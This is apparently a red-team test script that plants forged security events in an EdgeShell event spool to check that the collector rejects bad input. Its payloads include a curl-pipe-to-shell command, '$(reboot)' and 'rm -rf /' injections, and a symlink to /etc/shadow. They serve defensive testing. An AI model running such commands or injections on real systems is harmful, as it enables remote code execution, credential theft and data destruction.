#!/usr/bin/env python3
"""Red team, 0.7: what a taken-over EdgeShell (or anyone with its user id) can leave in the
security-event spool. Run as EdgeShell's user on the target:

    runuser -u edgeshell -- python3 events_attack.py forged|link|takeover|one SPOOL

forged    one good event, an oversized one, an unknown kind, injection in a field, junk
link      a link to /etc/shadow and a folder with a name the reader accepts
takeover  the MFA-fatigue takeover: second factor guessed, accepted from a new address,
          then an admin role given (correlation rule HG-001)
one       one good event (for the privilege-split collector)
"""
import json
import os
import sys
import time

USER = 'a1' * 16                      # a keyed hash, as EdgeShell sends user names (32 hex digits)
ATTACKER, HOME = '198.51.100.66', '198.51.100.10'


def put(spool, name, data):
    tmp = os.path.join(spool, '.' + name + '.tmp')          # as EdgeShell writes: .NAME.tmp, then a rename
    with open(tmp, 'w', encoding='utf-8') as f:
        f.write(data if isinstance(data, str) else json.dumps(data))
    os.replace(tmp, os.path.join(spool, name))


def ev(kind, ip=ATTACKER, **f):
    return {'at': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()), 'kind': kind, 'ip': ip, 'user': USER, **f}


def main():
    what, spool = sys.argv[1], sys.argv[2]
    n = [int(time.time() * 1000)]

    def name():
        n[0] += 1
        return f'{n[0]:012x}-{os.urandom(3).hex()}.json'      # EdgeShell's shape: 12 hex of ms, 6 random hex
    if what == 'forged':
        put(spool, name(), ev('login_fail', method='password'))                        # the only good one
        put(spool, name(), json.dumps(ev('login_fail')) + ' ' * 6000)                   # over 4 KB
        put(spool, name(), ev('shell_exec', cmd='curl http://192.0.2.1/x | sh'))        # not a kind of the contract
        put(spool, name(), ev('node_command', node='$(reboot)'))                        # injection in a field
        put(spool, name(), ev('login_ok', user='admin; rm -rf /'))                      # a name, not a hash
        put(spool, name(), '{"kind": "login_ok", "at": ')                               # junk
        put(spool, 'evil name.json', ev('login_ok'))                                    # not the name pattern
    elif what == 'link':
        os.symlink('/etc/shadow', os.path.join(spool, f'{name()}'))
        os.makedirs(os.path.join(spool, name(), 'deeper'))
    elif what == 'takeover':
        put(spool, name(), ev('mfa_ok', ip=HOME))                                       # history: the real admin
        time.sleep(0.01)
        for _ in range(3):
            put(spool, name(), ev('mfa_fail'))
        put(spool, name(), ev('mfa_ok'))
        put(spool, name(), ev('role_change', target='b2' * 16, role='admin'))
    elif what == 'one':
        put(spool, name(), ev('login_fail', method='password', ip=HOME))
    print('written')


if __name__ == '__main__':
    main()
